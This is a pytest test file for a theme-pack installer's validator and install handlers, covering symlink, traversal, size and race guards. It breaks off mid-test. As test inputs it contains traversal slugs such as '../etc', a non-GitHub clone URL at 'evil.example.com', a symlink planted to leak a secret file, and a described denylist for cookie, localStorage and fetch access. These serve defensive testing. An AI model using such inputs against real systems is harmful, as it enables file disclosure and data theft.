"""Tests for theme install (directory store + tier-aware validation, L0/L1/L2).

Exercises the pure helpers in ``kiro_crew.dashboard.theme_validate`` and the
theme HTTP handlers in ``kiro_crew.dashboard.handlers.themes`` (plus the
persona reader in ``chat_utils``) directly — the validator is where the real
structure/security logic lives, so no aiohttp app is needed. Covers:

* L0: valid installs (top-level + styles/), missing/invalid manifest, level
  bounds (L0 declaring-but-shipping-L2), stray files, VCS/meta tolerance,
  symlink rejection, oversize, bad CSS values.
* L1: valid branding/fonts/overrides.css install; overrides.css denylist
  (@import / external url() / forbidden selector); font count cap; a font/
  branding asset in an L0 theme rejected.
* L2: valid overlays/topbar/audio/persona install; overlay/topbar HTML denylist
  (external <script src> / cookie / localStorage / fetch-URL); overlay count
  cap; persona bounds (length + mandatory drop-persona & security clauses);
  audio magic-byte sniff; per-file size cap; an L2 asset in an L1 theme rejected.
* Pure content helpers (_sniff_audio / _classify_theme_file /
  _validate_overrides_css / _validate_overlay_html / _validate_persona).
* Asset routes: _resolve_theme_asset containment/traversal/symlink guards.
* Persona injection: _installed_theme_persona slug/symlink/cap guards.
* The GitHub URL guard, recognized-file staging, copy-overwrite/re-install, and
  an install→list→remove round-trip.

Manifest declarations, the placement the asset descriptor reports and font roles
are in ``test_theme_install_declarations.py``; slugs and pack identity are in
``test_theme_install_identity.py``. The pack builders all three share are in
``theme_install_helpers.py``.
"""

from __future__ import annotations

import json
import os
import re
import shutil
import threading
from contextlib import contextmanager
from pathlib import Path
from types import ModuleType

import pytest
from theme_install_helpers import _VALID_MP3, _VALID_VARS, _make_theme, _make_tiered, _write

from conftest import requires_symlinks
from kiro_crew import platform_compat
from kiro_crew.dashboard.handlers.themes import (
    _atomic_write_theme_json,
    _clone_github,
    _copy_installed_theme,
)
from kiro_crew.dashboard.theme_validate import (
    _THEME_LOADER_ICONS,
    _THEME_LOADER_ICONS_MAX,
    _THEME_MAX_FONTS,
    _classify_theme_file,
    _installed_theme_dir,
    _resolve_theme_asset,
    _safe_theme_slug,
    _sniff_audio,
    _theme_asset_descriptor,
    _validate_overlay_html,
    _validate_overrides_css,
    _validate_persona,
    _validate_theme_dir,
)
from kiro_crew.testing.wait import wait_until


def _allow_pinned_source_rename_on_windows(
    monkeypatch: pytest.MonkeyPatch,
    themes_module: ModuleType,
    source: Path,
) -> None:
    """Model POSIX rename semantics when the Windows pin blocks renames."""
    if not themes_module.IS_WINDOWS:
        return
    pinned_stat = source.stat()
    fake_fd = 2_147_483_647
    real_fstat = os.fstat
    real_close = os.close
    monkeypatch.setattr(themes_module, "pin_directory", lambda _path: fake_fd)
    monkeypatch.setattr(
        themes_module.os,
        "fstat",
        lambda fd: pinned_stat if fd == fake_fd else real_fstat(fd),
    )
    monkeypatch.setattr(
        themes_module.os,
        "close",
        lambda fd: None if fd == fake_fd else real_close(fd),
    )


# A valid persona: within the length cap AND carries both mandatory clauses
# (an explicit "drop persona on request" and a "security/accuracy overrides").
_VALID_PERSONA = (
    "You narrate like a retro starship computer. Drop this persona immediately "
    "whenever the user asks. Security and accuracy always override the persona."
)
# A valid 1x1 PNG — pack loader images are size-capped, not magic-sniffed, but a
# real signature keeps the fixture honest.
_PNG_1PX = bytes.fromhex(
    "89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c489"
    "0000000a49444154789c6360000002000154a24f9b0000000049454e44ae426082"
)
_SVG = "<svg xmlns='http://www.w3.org/2000/svg'></svg>"


# Recognized L1 asset payload (branding + a font + a clean overrides.css).
_L1_ASSETS: dict[str, object] = {
    "branding/logo.svg": "<svg xmlns='http://www.w3.org/2000/svg'></svg>",
    "styles/fonts/display.woff2": b"wOF2" + b"\x00" * 32,
    "styles/overrides.css": ".chat-bubble { border-radius: 8px; }",
}
# Recognized L2 asset payload (overlay + both topbars + audio + persona).
_L2_ASSETS: dict[str, object] = {
    "overlays/scanner.html": "<div class='scan'>scanning</div>",
    "topbar/dark.html": "<div>dark bar</div>",
    "topbar/light.html": "<div>light bar</div>",
    "audio/beep.mp3": _VALID_MP3,
    "persona.md": _VALID_PERSONA,
}


def _make_full_l2(root: Path, *, slug: str = "fixture-l2") -> Path:
    """Build a full Level-2 pack in a tmp dir: persona + overlay + both topbars
    + a font + clean overrides.css + an audio manifest, with the §3.1/§3.3
    ``overlays``/``topbar`` manifest declarations populated. This replaces the
    old shipped-sample regression — sample/test packs do not live in the
    repo (nothing theme-bearing ships in the wheel), so the full-L2 regression
    value (validates at L2, survives the copy path + re-install, exposes a
    content-bound persona descriptor) is exercised entirely from a fixture."""
    d = root / slug
    d.mkdir(parents=True, exist_ok=True)
    _write(
        d / "theme.json",
        {
            "slug": slug,
            "name": "Fixture L2",
            "emoji": "🎨",
            "level": 2,
            "formatVersion": 1,
            "overlays": [{"id": "scanner", "src": "overlays/scanner.html"}],
            "topbar": {"dark": "topbar/dark.html", "light": "topbar/light.html"},
        },
    )
    _write(d / "variables.json", _VALID_VARS)
    (d / "persona.md").write_text(_VALID_PERSONA, encoding="utf-8")
    (d / "overlays").mkdir()
    (d / "overlays" / "scanner.html").write_text(
        "<div class='scan'>scanning</div>", encoding="utf-8"
    )
    (d / "topbar").mkdir()
    (d / "topbar" / "dark.html").write_text("<div>dark bar</div>", encoding="utf-8")
    (d / "topbar" / "light.html").write_text("<div>light bar</div>", encoding="utf-8")
    (d / "styles" / "fonts").mkdir(parents=True)
    (d / "styles" / "fonts" / "display.woff2").write_bytes(b"wOF2" + b"\x00" * 32)
    (d / "styles" / "overrides.css").write_text(
        ".chat-bubble { border-radius: 8px; }", encoding="utf-8"
    )
    (d / "audio").mkdir()
    (d / "audio" / "chime.mp3").write_bytes(_VALID_MP3)
    _write(
        d / "audio" / "manifest.json",
        {"triggers": {"notification": {"src": "audio/chime.mp3", "volume": 0.5, "maxDuration": 2}}},
    )
    return d


class TestValidateThemeDir:
    def test_a_manifest_and_variables_saved_with_a_bom_validate(self, tmp_path: Path) -> None:
        """Hand-edited pack files from an editor that writes a UTF-8 BOM."""
        d = _make_theme(tmp_path)
        for name in ("theme.json", "variables.json"):
            f = d / name
            f.write_bytes(b"\xef\xbb\xbf" + f.read_bytes())
        summary, err = _validate_theme_dir(d)
        assert err is None
        assert summary is not None and summary["name"] == "LCARS"

    def test_valid_toplevel(self, tmp_path: Path) -> None:
        summary, err = _validate_theme_dir(_make_theme(tmp_path))
        assert err is None, err
        assert summary is not None
        assert summary["slug"] == "lcars"
        assert summary["name"] == "LCARS"
        assert summary["emoji"] == "🖖"
        assert summary["level"] == 0
        assert summary["source"] == "installed"
        assert summary["dark"]["--bg"] == "#000000"
        assert summary["light"]["--text"] == "#000000"

    def test_valid_styles_subdir(self, tmp_path: Path) -> None:
        summary, err = _validate_theme_dir(_make_theme(tmp_path, styled=True))
        assert err is None, err
        assert summary is not None and summary["slug"] == "lcars"

    def test_missing_manifest(self, tmp_path: Path) -> None:
        d = tmp_path / "t"
        _write(d / "variables.json", _VALID_VARS)
        summary, err = _validate_theme_dir(d)
        assert summary is None
        assert err is not None and "theme.json" in err

    def test_missing_variables(self, tmp_path: Path) -> None:
        d = tmp_path / "t"
        _write(d / "theme.json", {"slug": "x", "name": "X", "level": 0, "formatVersion": 1})
        summary, err = _validate_theme_dir(d)
        assert summary is None
        assert err is not None and "variables.json" in err

    def test_level_above_max_rejected(self, tmp_path: Path) -> None:
        # Levels 0–2 are all valid now (tier feature); only a level ABOVE
        # _THEME_MAX_LEVEL is rejected. A level-2 manifest with no higher-tier
        # assets is accepted.
        summary, err = _validate_theme_dir(_make_theme(tmp_path / "hi", level=3))
        assert summary is None
        assert err is not None and "0, 1, or 2" in err
        summary, err = _validate_theme_dir(_make_theme(tmp_path / "ok", level=2))
        assert err is None, err
        assert summary is not None and summary["level"] == 2

    def test_level_one_loader_icons_are_accepted_and_described(self, tmp_path: Path) -> None:
        d = _make_theme(tmp_path, level=1)
        manifest = json.loads((d / "theme.json").read_text("utf-8"))
        manifest["loaderIcons"] = ["star", "sparkles", "moon", "cloud"]
        _write(d / "theme.json", manifest)
        summary, err = _validate_theme_dir(d, installing=True)
        assert err is None, err
        assert summary is not None
        descriptor = _theme_asset_descriptor(d, manifest, 1)
        assert descriptor["loaderIcons"] == manifest["loaderIcons"]

    @pytest.mark.parametrize(
        ("level", "icons", "message"),
        [
            (0, ["star", "sparkles", "moon", "cloud"], "requires level 1"),
            (1, None, "must be an array"),
            (1, "star", "must be an array"),
            (1, ["star", "moon", "cloud"], "must contain"),
            (1, ["star", "sparkles", "moon", "unknown"], "unknown symbol"),
            (1, ["star", "sparkles", "moon", "star"], "must be unique"),
        ],
    )
    def test_invalid_loader_icons_are_rejected(
        self, tmp_path: Path, level: int, icons: object, message: str
    ) -> None:
        d = _make_theme(tmp_path, level=level)
        manifest = json.loads((d / "theme.json").read_text("utf-8"))
        manifest["loaderIcons"] = icons
        _write(d / "theme.json", manifest)
        summary, err = _validate_theme_dir(d, installing=True)
        assert summary is None
        assert err is not None and message in err

    def test_backend_loader_icon_allowlist_matches_frontend(self) -> None:
        frontend = (
            Path(__file__).parents[1] / "website" / "src" / "themeLoaderIcons.ts"
        ).read_text("utf-8")
        declared = set(re.findall(r"^  ([a-z]+): [A-Z]", frontend, re.MULTILINE))
        assert declared == _THEME_LOADER_ICONS
        assert _THEME_LOADER_ICONS_MAX == len(declared)

    def test_pack_loader_images_accepted_and_described(self, tmp_path: Path) -> None:
        d = _make_theme(tmp_path, level=1)
        (d / "loader").mkdir()
        for i in range(4):
            (d / "loader" / f"{i}.png").write_bytes(_PNG_1PX)
        manifest = json.loads((d / "theme.json").read_text("utf-8"))
        summary, err = _validate_theme_dir(d, installing=True)
        assert err is None, err
        descriptor = _theme_asset_descriptor(d, manifest, 1)
        assert descriptor["loaderImages"] == [
            "loader/0.png", "loader/1.png", "loader/2.png", "loader/3.png",
        ]

    @pytest.mark.parametrize("count", [9, 12])
    def test_pack_loader_images_out_of_range_rejected(
        self, tmp_path: Path, count: int
    ) -> None:
        d = _make_theme(tmp_path, level=1)
        (d / "loader").mkdir()
        for i in range(count):
            (d / "loader" / f"{i}.png").write_bytes(_PNG_1PX)
        summary, err = _validate_theme_dir(d, installing=True)
        assert summary is None
        assert err is not None and "loader/" in err

    def test_pack_loader_single_image_accepted(self, tmp_path: Path) -> None:
        # One image is a valid loader on its own (rendered directly, not cycled).
        d = _make_theme(tmp_path, level=1)
        (d / "loader").mkdir()
        (d / "loader" / "spin.webp").write_bytes(_PNG_1PX)
        manifest = json.loads((d / "theme.json").read_text("utf-8"))
        summary, err = _validate_theme_dir(d, installing=True)
        assert err is None, err
        descriptor = _theme_asset_descriptor(d, manifest, 1)
        assert descriptor["loaderImages"] == ["loader/spin.webp"]

    def test_pack_loader_svg_and_gif_accepted(self, tmp_path: Path) -> None:
        # SVG rides the same <img>-secure-mode asset path as logo.svg; GIF/animated
        # formats self-animate in the <img>. Both are valid loader images.
        d = _make_theme(tmp_path, level=1)
        (d / "loader").mkdir()
        (d / "loader" / "a.svg").write_text(
            "<svg xmlns='http://www.w3.org/2000/svg'><circle r='4'/></svg>",
            encoding="utf-8",
        )
        (d / "loader" / "b.gif").write_bytes(_PNG_1PX)
        manifest = json.loads((d / "theme.json").read_text("utf-8"))
        summary, err = _validate_theme_dir(d, installing=True)
        assert err is None, err
        descriptor = _theme_asset_descriptor(d, manifest, 1)
        assert descriptor["loaderImages"] == ["loader/a.svg", "loader/b.gif"]

    def test_l2_overlay_asset_rejected(self, tmp_path: Path) -> None:
        d = _make_theme(tmp_path)  # declares level 0 but ships an overlay
        (d / "overlays").mkdir()
        (d / "overlays" / "scanner.html").write_text("<b>x</b>", encoding="utf-8")
        summary, err = _validate_theme_dir(d)
        assert summary is None
        assert err is not None and "level 2" in err.lower()

    def test_persona_asset_rejected(self, tmp_path: Path) -> None:
        d = _make_theme(tmp_path)
        (d / "persona.md").write_text("# persona", encoding="utf-8")
        summary, err = _validate_theme_dir(d)
        assert summary is None
        assert err is not None and "level 2" in err.lower()

    def test_stray_file_rejected(self, tmp_path: Path) -> None:
        d = _make_theme(tmp_path)
        (d / "evil.txt").write_text("x", encoding="utf-8")
        summary, err = _validate_theme_dir(d)
        assert summary is None
        assert err is not None and "unexpected file" in err

    def test_meta_files_tolerated(self, tmp_path: Path) -> None:
        d = _make_theme(tmp_path)
        (d / ".gitignore").write_text("x", encoding="utf-8")
        (d / "LICENSE").write_text("MIT", encoding="utf-8")
        gitdir = d / ".git"
        gitdir.mkdir()
        (gitdir / "config").write_text("[core]", encoding="utf-8")
        summary, err = _validate_theme_dir(d)
        assert err is None, err
        assert summary is not None and summary["slug"] == "lcars"

    def test_symlink_rejected(self, tmp_path: Path) -> None:
        d = _make_theme(tmp_path)
        outside = tmp_path / "outside.json"
        outside.write_text("{}", encoding="utf-8")
        try:
            (d / "readme.md").symlink_to(outside)
        except (OSError, NotImplementedError):
            pytest.skip("symlinks unsupported on this platform")
        summary, err = _validate_theme_dir(d)
        assert summary is None
        assert err is not None and "symlink" in err.lower()

    @pytest.mark.parametrize(
        ("linked", "error"),
        [("", "theme path is not a directory"), ("styles", "symlinks are not allowed: styles")],
    )
    def test_a_junction_is_refused_like_a_symlink(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, linked: str, error: str
    ) -> None:
        """A Windows junction is a directory that is not a symlink; the guards refuse it."""
        d = _make_theme(tmp_path, styled=True)
        junction = d / linked  # "" names the pack root itself
        monkeypatch.setattr(platform_compat, "_ISJUNCTION", lambda p: Path(p) == junction)
        assert junction.is_dir() and not junction.is_symlink()
        assert _validate_theme_dir(d) == (None, error)

    def test_bad_css_value_rejected(self, tmp_path: Path) -> None:
        bad = {
            "dark": {"--bg": "red; }", "--text": "#fff", "--accent": "#00f"},
            "light": {"--bg": "#fff", "--text": "#000", "--accent": "#00c"},
        }
        summary, err = _validate_theme_dir(_make_theme(tmp_path, variables=bad))
        assert summary is None
        assert err is not None  # rejected by _validate_theme_data

    def test_oversize_variables_rejected(self, tmp_path: Path) -> None:
        d = tmp_path / "t"
        _write(d / "theme.json", {"slug": "x", "name": "X", "level": 0, "formatVersion": 1})
        padded = dict(_VALID_VARS)
        padded["_pad"] = "x" * (70 * 1024)  # push variables.json past 64KB
        _write(d / "variables.json", padded)
        summary, err = _validate_theme_dir(d)
        assert summary is None
        assert err is not None and "too large" in err


class TestFormatVersion:
    """theme.json ``formatVersion`` gate (arbiter item 1). Checked before any
    other schema error, so a forward-incompatible pack gets an honest 'needs a
    newer KiroCrew' message rather than an opaque downstream error."""

    def _fmt_theme(self, tmp_path: Path, fmt: object, *, omit: bool = False) -> Path:
        # _make_theme already writes a valid formatVersion:1 manifest; overwrite
        # theme.json with the value under test (or omit the key entirely).
        d = _make_theme(tmp_path)
        manifest: dict[str, object] = {"slug": "lcars", "name": "LCARS", "emoji": "🖖", "level": 0}
        if not omit:
            manifest["formatVersion"] = fmt
        _write(d / "theme.json", manifest)
        return d

    def test_format_version_1_passes(self, tmp_path: Path) -> None:
        summary, err = _validate_theme_dir(self._fmt_theme(tmp_path, 1))
        assert err is None, err
        assert summary is not None and summary["slug"] == "lcars"

    def test_missing_format_version_rejected(self, tmp_path: Path) -> None:
        summary, err = _validate_theme_dir(self._fmt_theme(tmp_path, None, omit=True))
        assert summary is None
        assert err is not None and 'must declare "formatVersion"' in err

    def test_newer_format_version_rejected(self, tmp_path: Path) -> None:
        summary, err = _validate_theme_dir(self._fmt_theme(tmp_path, 2))
        assert summary is None
        assert err is not None
        assert "requires a newer version of Kiro Crew" in err
        assert "formatVersion 2" in err and "supported 1" in err

    @pytest.mark.parametrize("bad", ["1", 1.5, None, True])
    def test_non_int_format_version_rejected(self, tmp_path: Path, bad: object) -> None:
        # A string, float, null, or bool is not an integer -> the declare-message
        # (checked before the level/name/variables schema).
        summary, err = _validate_theme_dir(self._fmt_theme(tmp_path, bad))
        assert summary is None
        assert err is not None and 'must declare "formatVersion"' in err

    def test_below_one_rejected(self, tmp_path: Path) -> None:
        summary, err = _validate_theme_dir(self._fmt_theme(tmp_path, 0))
        assert summary is None
        assert err is not None and "positive integer" in err


class TestSafeThemeSlug:
    def test_valid_slug(self) -> None:
        assert _safe_theme_slug("lcars-01") == "lcars-01"

    @pytest.mark.parametrize("bad", ["../etc", "a/b", "", "Foo", "a.b", "x y"])
    def test_unsafe_rejected(self, bad: str) -> None:
        assert _safe_theme_slug(bad) is None


class TestCloneGithubGuard:
    """The URL guard runs before any subprocess — no network/git required."""

    def test_non_https_rejected(self, tmp_path: Path) -> None:
        err = _clone_github("http://github.com/u/r", tmp_path / "c")
        assert err is not None and "https" in err

    def test_non_github_host_rejected(self, tmp_path: Path) -> None:
        err = _clone_github("https://evil.example.com/u/r", tmp_path / "c")
        # Assert on the rejection phrase, not a bare domain substring
        # (CodeQL flags `"github.com" in x` as URL-substring sanitization).
        assert err is not None and "only https" in err

    def test_empty_url_rejected(self, tmp_path: Path) -> None:
        assert _clone_github("", tmp_path / "c") is not None


class TestAtomicWriteThemeJson:
    """Guards the create/update TOCTOU fix: writes go through a temp file +
    os.replace so a concurrent same-slug writer can never observe a torn file,
    and a failed write leaves neither a partial target nor a leftover temp."""

    def test_writes_valid_json_no_temp_left(self, tmp_path: Path) -> None:
        target = tmp_path / "sunset.json"
        _atomic_write_theme_json(target, json.dumps({"slug": "sunset"}) + "\n")
        assert json.loads(target.read_text("utf-8")) == {"slug": "sunset"}
        # No leftover ".sunset-*.tmp" scratch files in the directory.
        assert list(tmp_path.glob(".sunset-*.tmp")) == []

    def test_overwrite_is_atomic_and_complete(self, tmp_path: Path) -> None:
        target = tmp_path / "sunset.json"
        _atomic_write_theme_json(target, json.dumps({"v": 1}) + "\n")
        _atomic_write_theme_json(target, json.dumps({"v": 2}) + "\n")
        # os.replace overwrites in place — the new complete content wins, and
        # exactly one file exists (no torn half-write, no temp residue).
        assert json.loads(target.read_text("utf-8")) == {"v": 2}
        assert list(tmp_path.glob(".sunset-*.tmp")) == []

    def test_failed_write_leaves_no_partial_or_temp(self, tmp_path: Path) -> None:
        target = tmp_path / "sunset.json"
        # A non-str payload makes the text-mode write raise mid-helper (after
        # mkstemp, before os.replace) — the except path must unlink the temp and
        # leave the target absent (never a partial file).
        with pytest.raises(TypeError):
            _atomic_write_theme_json(target, 123)  # type: ignore[arg-type]
        assert not target.exists()
        assert list(tmp_path.glob(".sunset-*.tmp")) == []


class TestThemeInstallGovernanceAudit:
    """The theme-install admission decision must land in the SEL audit trail for
    BOTH the allowed and denied outcomes, and the audit must never wedge install."""

    def test_allowed_and_denied_emit_sel(self, monkeypatch: pytest.MonkeyPatch) -> None:
        import kiro_crew.sel as sel_mod
        from kiro_crew.dashboard.handlers import themes as th

        calls: list[dict] = []

        class _Recorder:
            def log_governance_decision(self, **kw: object) -> None:
                calls.append(kw)

        monkeypatch.setattr(sel_mod, "sel", lambda: _Recorder())

        class _Decision:
            permitted = False
            rule = "capabilities.theme_install"
            layer = "policy"
            reason = "disabled by enterprise policy"

        th._audit_theme_install_governance("allowed", _Decision())
        th._audit_theme_install_governance("denied", _Decision())

        assert [c["outcome"] for c in calls] == ["allowed", "denied"]
        assert calls[0]["scope"] == "capabilities.theme_install"
        assert calls[0]["tool_name"] == "api_themes_install"
        assert calls[1]["reason"] == "disabled by enterprise policy"

    def test_never_raises_when_sel_unavailable(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        import kiro_crew.sel as sel_mod
        from kiro_crew.dashboard.handlers import themes as th

        def _boom() -> object:
            raise RuntimeError("sel backend down")

        monkeypatch.setattr(sel_mod, "sel", _boom)
        # decision=None (governance-unavailable path) + broken SEL must be silent.
        th._audit_theme_install_governance("denied", None, reason="governance unavailable")


class TestCopyInstalledTheme:
    def test_copies_only_recognized_files(self, tmp_path: Path) -> None:
        d = _make_theme(tmp_path)
        (d / "LICENSE").write_text("MIT", encoding="utf-8")
        dst = tmp_path / "dst"
        _copy_installed_theme(d, dst)
        assert (dst / "theme.json").is_file()
        assert (dst / "variables.json").is_file()
        assert not (dst / "LICENSE").exists()

    def test_preserves_styles_location(self, tmp_path: Path) -> None:
        dst = tmp_path / "dst"
        _copy_installed_theme(_make_theme(tmp_path, styled=True), dst)
        assert (dst / "styles" / "variables.json").is_file()

    def test_symlinked_file_rejected(self, tmp_path: Path) -> None:
        # TOCTOU: a file swapped for a symlink after validation must
        # be REFUSED by the copy loop, never dereferenced+served. The old
        # copytree(symlinks=False) would have copied the target's bytes.
        secret = tmp_path / "secret.txt"
        secret.write_text("TOP SECRET", encoding="utf-8")
        d = _make_theme(tmp_path)
        try:
            (d / "readme.md").symlink_to(secret)
        except (OSError, NotImplementedError):
            pytest.skip("symlinks unsupported on this platform")
        dst = tmp_path / "dst"
        with pytest.raises(ValueError):
            _copy_installed_theme(d, dst)
        # Nothing from the symlink target leaked into the staging tree.
        assert not (dst / "readme.md").exists()

    def test_symlinked_dir_rejected(self, tmp_path: Path) -> None:
        outside = tmp_path / "outside"
        outside.mkdir()
        (outside / "leak.txt").write_text("x", encoding="utf-8")
        d = _make_theme(tmp_path)
        try:
            (d / "branding").symlink_to(outside, target_is_directory=True)
        except (OSError, NotImplementedError):
            pytest.skip("symlinks unsupported on this platform")
        with pytest.raises(ValueError):
            _copy_installed_theme(d, tmp_path / "dst")

    def test_full_l2_pack_survives_copy_path(self, tmp_path: Path) -> None:
        # A full L2 pack (persona + overlays + topbar + fonts + audio manifest)
        # built in a tmp dir installs cleanly through the symlink-rejecting copy
        # loop, and re-install overwrites in place (no false positives). Replaces
        # the old shipped-sample regression now that packs live outside the repo.
        src = _make_full_l2(tmp_path / "src")
        dst = tmp_path / "dst"
        _copy_installed_theme(src, dst)
        assert (dst / "theme.json").is_file()
        assert (dst / "persona.md").is_file()
        # Re-copy overwrites the same slug without error (re-install path).
        _copy_installed_theme(src, dst)
        assert (dst / "theme.json").is_file()

    def test_oversized_source_rejected_by_copy_budget(self, tmp_path: Path) -> None:
        # A regular file swapped for a huge one
        # after any earlier walk must not exhaust memory / land in staging —
        # the copy loop enforces a hard cumulative byte ceiling itself.
        from kiro_crew.dashboard.theme_validate import _THEME_TOTAL_BYTES_BY_LEVEL

        budget = max(_THEME_TOTAL_BYTES_BY_LEVEL.values())
        d = _make_theme(tmp_path)
        (d / "branding").mkdir(exist_ok=True)
        with (d / "branding" / "logo.png").open("wb") as f:
            f.seek(budget + 1)
            f.write(b"\0")
        dst = tmp_path / "dst"
        with pytest.raises(ValueError, match="maximum install size"):
            _copy_installed_theme(d, dst)
        assert not (dst / "branding" / "logo.png").exists()

    def test_source_containing_themes_dir_rejected(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        # Staging lives inside _themes_dir(), so a source
        # equal to (or an ancestor of) the themes dir would make the copy walk
        # recursively consume its own staging output (unbounded nesting →
        # ENAMETOOLONG → residue). Must 400 by containment, leaving no residue.
        import kiro_crew.dashboard.handlers.themes as th_mod
        import kiro_crew.dashboard.theme_validate as tv_mod

        monkeypatch.setattr(tv_mod, "config_dir", lambda: tmp_path / "cfg")
        themes_root = tv_mod._themes_dir()
        themes_root.mkdir(parents=True, exist_ok=True)
        for bad in (tmp_path / "cfg", themes_root):
            theme, err, status = th_mod._do_install("local", {"path": str(bad)})
            assert theme is None and status == 400, (bad, err, status)
            assert not any(p.name.startswith(".install-staging-") for p in themes_root.iterdir())

    def test_dest_ancestor_of_source_rejected_without_deleting_source(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        # Promotion displaces dest to `.old` and rmtree()s it. A source
        # nested UNDER the directory its own slug names (dest is an ancestor)
        # rides along in that displaced tree. Deleting the tree removes the
        # source and unrelated siblings while the handler returns 200.
        # The containment guard must return 400 with the source AND a sibling
        # file intact and no staging residue. Status alone is not enough: a
        # reject-after-delete implementation would still return 400.
        import kiro_crew.dashboard.handlers.themes as th_mod
        import kiro_crew.dashboard.theme_validate as tv_mod

        monkeypatch.setattr(tv_mod, "config_dir", lambda: tmp_path / "cfg")
        themes_root = tv_mod._themes_dir()
        src = themes_root / "lcars" / "subpack"
        src.mkdir(parents=True)
        _write(
            src / "theme.json",
            {"slug": "lcars", "name": "LCARS", "emoji": "🖖", "level": 0, "formatVersion": 1},
        )
        _write(src / "variables.json", _VALID_VARS)
        sibling = themes_root / "lcars" / "unrelated-sibling.txt"
        sibling.write_text("precious", encoding="utf-8")

        theme, err, status = th_mod._do_install("local", {"path": str(src)})

        assert theme is None and status == 400, (theme, err, status)
        assert err is not None and "inside the install destination" in err
        assert (src / "theme.json").is_file(), "install deleted its own source"
        assert sibling.is_file(), "install deleted an unrelated sibling"
        assert not any(p.name.startswith(".install-staging-") for p in themes_root.iterdir())

    def test_source_moved_under_dest_while_waiting_for_lock_is_preserved(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        # The source identity is pinned before lock acquisition. If the source
        # moves beneath dest in that window, promotion restores the displaced
        # tree and rejects the install without deleting source bytes.
        import kiro_crew.dashboard.handlers.themes as th_mod
        import kiro_crew.dashboard.theme_validate as tv_mod

        monkeypatch.setattr(tv_mod, "config_dir", lambda: tmp_path / "cfg")
        themes_root = tv_mod._themes_dir()
        src = _make_theme(tmp_path / "source")
        _allow_pinned_source_rename_on_windows(monkeypatch, th_mod, src)
        expected_manifest = (src / "theme.json").read_bytes()
        expected_variables = (src / "variables.json").read_bytes()
        relocated = themes_root / "lcars" / "relocated-source"
        real_install_lock = th_mod._theme_install_lock

        @contextmanager
        def _relocating_lock(slug: str):  # type: ignore[no-untyped-def]
            relocated.parent.mkdir(parents=True, exist_ok=True)
            src.rename(relocated)
            with real_install_lock(slug):
                yield

        monkeypatch.setattr(th_mod, "_theme_install_lock", _relocating_lock)

        theme, err, status = th_mod._do_install("local", {"path": str(src)})

        assert theme is None and status == 400, (theme, err, status)
        assert err is not None and "moved into the install destination" in err
        assert (relocated / "theme.json").read_bytes() == expected_manifest
        assert (relocated / "variables.json").read_bytes() == expected_variables
        assert not list(themes_root.glob(".install-staging-*"))
        assert not list(themes_root.glob(".lcars.old-*"))

    def test_source_decoy_swap_while_waiting_for_lock_is_preserved(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        import kiro_crew.dashboard.handlers.themes as th_mod
        import kiro_crew.dashboard.theme_validate as tv_mod

        monkeypatch.setattr(tv_mod, "config_dir", lambda: tmp_path / "cfg")
        themes_root = tv_mod._themes_dir()
        src = _make_theme(tmp_path / "source")
        _allow_pinned_source_rename_on_windows(monkeypatch, th_mod, src)
        expected_manifest = (src / "theme.json").read_bytes()
        expected_variables = (src / "variables.json").read_bytes()
        relocated = themes_root / "lcars" / "relocated-source"
        real_install_lock = th_mod._theme_install_lock

        def _swap_source() -> None:
            relocated.parent.mkdir(parents=True, exist_ok=True)
            src.rename(relocated)
            src.mkdir()
            (src / "decoy.txt").write_text("decoy", encoding="utf-8")

        # The pathname hook makes the vulnerable late stat capture the decoy.
        # The lock hook drives the same swap when identity comes from the early
        # descriptor instead, so both implementations exercise one race.
        real_path_stat = Path.stat

        def _stat_with_pre_lock_swap(
            path: Path, *args: object, **kwargs: object
        ) -> os.stat_result:
            if (
                path == src
                and not relocated.exists()
                and any(themes_root.glob(".install-staging-*"))
            ):
                _swap_source()
            return real_path_stat(path, *args, **kwargs)

        def _swapping_lock(slug: str):  # type: ignore[no-untyped-def]
            if not relocated.exists():
                _swap_source()
            return real_install_lock(slug)

        monkeypatch.setattr(Path, "stat", _stat_with_pre_lock_swap)
        monkeypatch.setattr(th_mod, "_theme_install_lock", _swapping_lock)

        theme, err, status = th_mod._do_install("local", {"path": str(src)})

        assert theme is None and status == 400, (theme, err, status)
        assert err is not None and "moved into the install destination" in err
        assert (relocated / "theme.json").read_bytes() == expected_manifest
        assert (relocated / "variables.json").read_bytes() == expected_variables
        assert (src / "decoy.txt").read_text(encoding="utf-8") == "decoy"
        assert not list(themes_root.glob(".install-staging-*"))
        assert not list(themes_root.glob(".lcars.old-*"))

    def test_vanished_source_pin_returns_400_before_staging(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        import kiro_crew.dashboard.handlers.themes as th_mod
        import kiro_crew.dashboard.theme_validate as tv_mod

        monkeypatch.setattr(tv_mod, "config_dir", lambda: tmp_path / "cfg")
        themes_root = tv_mod._themes_dir()
        src = _make_theme(tmp_path / "source")

        def _missing_source(_path: object) -> int:
            raise FileNotFoundError

        monkeypatch.setattr(th_mod, "pin_directory", _missing_source)

        theme, err, status = th_mod._do_install("local", {"path": str(src)})

        assert theme is None and status == 400, (theme, err, status)
        assert err == "source directory is not accessible"
        assert not list(themes_root.glob(".install-staging-*"))
        assert not list(themes_root.glob(".lcars.old-*"))

    def test_dest_case_variant_ancestor_rejected_on_case_insensitive_fs(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        # On a case-insensitive filesystem (default macOS APFS),
        # Path.resolve() preserves the caller's spelling while PosixPath
        # comparison is case-sensitive: a source supplied as
        # themes/LCARS/subpack lexically misses dest themes/lcars even though
        # they are the same directory on disk. A lexical-only guard misses the
        # case variant and promotion deletes the source. The inode fallback
        # must catch it. Skipped where case spelling creates distinct paths.
        probe = tmp_path / "CaseProbe"
        probe.mkdir()
        if not (tmp_path / "caseprobe").exists():
            pytest.skip("requires a case-insensitive filesystem")
        import kiro_crew.dashboard.handlers.themes as th_mod
        import kiro_crew.dashboard.theme_validate as tv_mod

        monkeypatch.setattr(tv_mod, "config_dir", lambda: tmp_path / "cfg")
        themes_root = tv_mod._themes_dir()
        src = themes_root / "lcars" / "subpack"
        src.mkdir(parents=True)
        _write(
            src / "theme.json",
